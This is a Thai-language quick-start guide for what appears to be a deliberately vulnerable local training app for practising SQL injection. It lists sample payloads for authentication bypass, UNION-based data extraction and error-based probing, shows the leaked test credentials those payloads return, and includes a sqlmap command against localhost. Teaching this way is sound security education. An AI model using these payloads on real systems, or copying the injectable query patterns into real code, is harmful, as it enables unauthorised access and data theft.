# 🚀 Quick Start Guide - Web Security Testing Tool

## TL;DR - เริ่มต้นใน 5 นาที

```bash
# 1. ติดตั้ง dependencies
npm install

# 2. เริ่มต้นแอปพลิเคชัน
npm start

# 3. เปิดเบราว์เซอร์
# ไปที่: http://localhost:3000

# 4. ทดสอบ SQL injection พื้นฐาน
npm test
```

---

## 📋 สิ่งที่คุณจะได้

### ✅ ระบบที่พร้อมใช้งาน
- 🎯 **6 ประเภทช่องโหว่ SQL Injection** ที่แตกต่างกัน
- 🌐 **Web Interface** สำหรับทดสอบแบบ interactive
- 🤖 **Automated Testing Scripts** ที่ใช้งานง่าย
- 📊 **ผลการทดสอบแบบ real-time**

### 🎓 ประเภทช่องโหว่ที่ทดสอบได้

| ประเภท | Endpoint | ตัวอย่าง Payload |
|--------|----------|------------------|
| **GET Parameter** | `/api/user?id=1` | `1 OR 1=1` |
| **POST Parameter** | `/api/login` | `admin' OR '1'='1' --` |
| **Search/LIKE** | `/api/search?q=test` | `%' OR '1'='1` |
| **Union-based** | `/api/product?id=1` | `1 UNION SELECT 1,2,3` |
| **Error-based** | `/api/category?cat_id=1` | `1'` |
| **Cookie** | `/api/profile` | Cookie: `sessionId=1'` |

---

## ⚡ การเริ่มต้นแบบด่วน

### Option 1: ใช้ Web Interface 🌐

```bash
# เริ่มต้นเซิร์ฟเวอร์
npm start

# เปิด browser: http://localhost:3000
# กดปุ่ม "Test" ในแต่ละ section
```

**ทดลองใส่ payloads เหล่านี้:**
- User ID: `1 OR 1=1`
- Username: `admin' OR '1'='1' --`
- Search: `laptop' OR '1'='1`

### Option 2: ใช้ Command Line 💻

```bash
# ทดสอบพื้นฐานด้วย built-in script
npm test

# ผลลัพธ์ที่คาดหวัง:
# ✅ VULNERABLE - SQL injection detected!
# ✅ Returned 2 users (instead of 1)
```

### Option 3: ใช้ SQLmap (ขั้นสูง) 🔧

```bash
# ติดตั้ง Python + SQLmap (ถ้ายังไม่มี)
# แล้วรันคำสั่ง:

python sqlmap.py -u "http://localhost:3000/api/user?id=1"
```

---

## 🎯 ตัวอย่างการทดสอบ

### Test Case 1: Authentication Bypass

**ขั้นตอน:**
1. ไปที่ http://localhost:3000
2. ในส่วน "Login (POST Parameter)"
3. ใส่ Username: `admin' OR '1'='1' --`
4. ใส่ Password: `anything`
5. กด "Test Login"

**ผลลัพธ์ที่คาดหวัง:**
```json
{
  "success": true,
  "user": {
    "id": 1,
    "username": "admin",
    "password": "admin123",
    "email": "admin@test.com",
    "role": "admin"
  },
  "query": "SELECT * FROM users WHERE username = 'admin' OR '1'='1' --' AND password = 'anything'"
}
```

### Test Case 2: Data Extraction

**ขั้นตอน:**
1. ในส่วน "User Lookup"
2. ใส่ User ID: `1 UNION SELECT 999,'hacked','password','email','admin'`
3. กด "Test Lookup"

**ผลลัพธ์ที่คาดหวัง:**
```json
{
  "users": [
    {
      "id": 1,
      "username": "admin",
      "password": "admin123",
      "email": "admin@test.com",
      "role": "admin"
    },
    {
      "id": 999,
      "username": "hacked",
      "password": "password",
      "email": "email",
      "role": "admin"
    }
  ]
}
```

---

## 🔍 สัญญาณที่บ่งบอกว่ามีช่องโหว่

### ✅ การโจมตีสำเร็จ
- 🔴 **ข้อมูลมากกว่าที่คาดหวัง** (เช่น ขอ user 1 คน แต่ได้หลายคน)
- 🔴 **Authentication bypass** (login สำเร็จโดยไม่ใส่ password ที่ถูก)
- 🔴 **SQL Error messages** (เห็น error ของฐานข้อมูล)
- 🔴 **เห็น SQL query** ในการตอบกลับ

### ❌ การโจมตีไม่สำเร็จ
- ✅ **ข้อมูลปกติ** (ได้ผลลัพธ์ตามที่คาดหวัง)
- ✅ **Generic error** (ไม่เห็น SQL details)
- ✅ **Input validation error** (ระบบตรวจจับ input ผิดปกติ)

---

## 🛠️ Troubleshooting

### ปัญหาที่พบบ่อย

#### 1. เซิร์ฟเวอร์ไม่เริ่ม
```bash
# ตรวจสอบว่ามี Node.js แล้วหรือยัง
node --version

# ติดตั้ง dependencies
npm install

# ลองเปลี่ยน port (ถ้า 3000 ถูกใช้งาน)
PORT=3001 npm start
```

#### 2. ไม่เห็นผลการทดสอบ
```bash
# ตรวจสอบว่าเซิร์ฟเวอร์ทำงาน
curl http://localhost:3000/api/endpoints

# ลองเปิด browser ใหม่
# หรือใช้ incognito mode
```

#### 3. Python/SQLmap ไม่พบ
```bash
# ดาวน์โหลด Python จาก: https://www.python.org/downloads/
# จากนั้น:
pip install sqlmap

# หรือใช้ built-in testing แทน:
npm test
```

---

## 📚 เอกสารเพิ่มเติม

### 📖 คู่มือฉบับสมบูรณ์
- **[DETAILED_GUIDE.md](./DETAILED_GUIDE.md)** - คู่มือใช้งานแบบละเอียด
- **[SECURITY_ANALYSIS.md](./SECURITY_ANALYSIS.md)** - การวิเคราะห์เชิงลึก
- **[README.md](./README.md)** - ข้อมูลพื้นฐานโปรเจค

### 🔗 Resources ภายนอก
- [OWASP SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [SQLmap Documentation](https://github.com/sqlmapproject/sqlmap/wiki)
- [SQL Injection Tutorial](https://portswigger.net/web-security/sql-injection)

---

## ⚠️ คำเตือนสำคัญ

```
🚨 สำคัญมาก - อ่านก่อนใช้งาน 🚨

✅ ใช้เฉพาะการเรียนรู้และทดสอบ
✅ ใช้ใน isolated environment เท่านั้น
❌ ห้าม deploy ใน production
❌ ห้าม expose ออกสู่ internet
❌ ห้ามทดสอบกับระบบที่ไม่ได้รับอนุญาต

การใช้งานผิดวัตถุประสงค์อาจผิดกฎหมาย!
```

---

## 🎉 พร้อมแล้ว!

ตอนนี้คุณพร้อมที่จะ:
- ✅ ทำความเข้าใจกับ SQL Injection
- ✅ ทดสอบแบบ hands-on
- ✅ เรียนรู้วิธีการป้องกัน
- ✅ ฝึกใช้เครื่องมือระดับมืออาชีพ

**Happy Learning! 🎓**

---

*สร้างโดย: Web Security Testing Tool Project*  
*อัพเดทล่าสุด: ${new Date().toLocaleDateString('th-TH')}*